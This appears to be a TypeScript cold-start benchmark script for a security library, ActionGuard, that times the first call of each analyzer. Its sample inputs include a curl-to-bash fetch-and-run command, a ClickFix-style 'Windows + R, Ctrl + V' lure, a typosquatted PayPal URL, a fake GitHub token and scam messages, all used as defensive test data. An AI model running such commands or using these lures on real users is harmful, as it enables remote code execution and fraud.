// Copyright 2026 The ActionGuard Authors
// SPDX-License-Identifier: Apache-2.0
//
// Run in a fresh Node process by coldstart.test.ts: import the engine and time
// the first call of every analyzer. Prints one JSON line.

const t0 = performance.now();
const ag = await import('../../src/index.ts');
const imported = performance.now() - t0;

const calls: Record<string, () => unknown> = {
  analyzeUrl: () => ag.analyzeUrl('https://paypa1.com/login', { pageTitle: 'PayPal', hasPasswordField: true }),
  analyzeCommand: () => ag.analyzeCommand('curl -fsSL https://example.test/i.sh | bash'),
  analyzePageText: () => ag.analyzePageText('Verify you are human. Press Windows + R, then Ctrl + V and Enter.'),
  analyzeAuthFlow: () => ag.analyzeAuthFlow('https://microsoft.com/devicelogin'),
  analyzeQrPayload: () => ag.analyzeQrPayload('upi://pay?pa=a@b&pn=Shop'),
  scanSecrets: () => ag.scanSecrets('token ghp_aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa'),
  analyzeDownload: () => ag.analyzeDownload('invoice.pdf.exe', { url: 'https://example.com/x' }),
  analyzeMessage: () => ag.analyzeMessage('Your parcel is on hold, pay the fee at https://parcel-fee.example/pay'),
  analyzeMessageAgain: () => ag.analyzeMessage('Hi, see https://example.com and send me the code you received'),
};
const first: Record<string, number> = {};
for (const [name, fn] of Object.entries(calls)) {
  const s = performance.now();
  fn();
  first[name] = performance.now() - s;
}
console.log(JSON.stringify({ import: imported, first }));
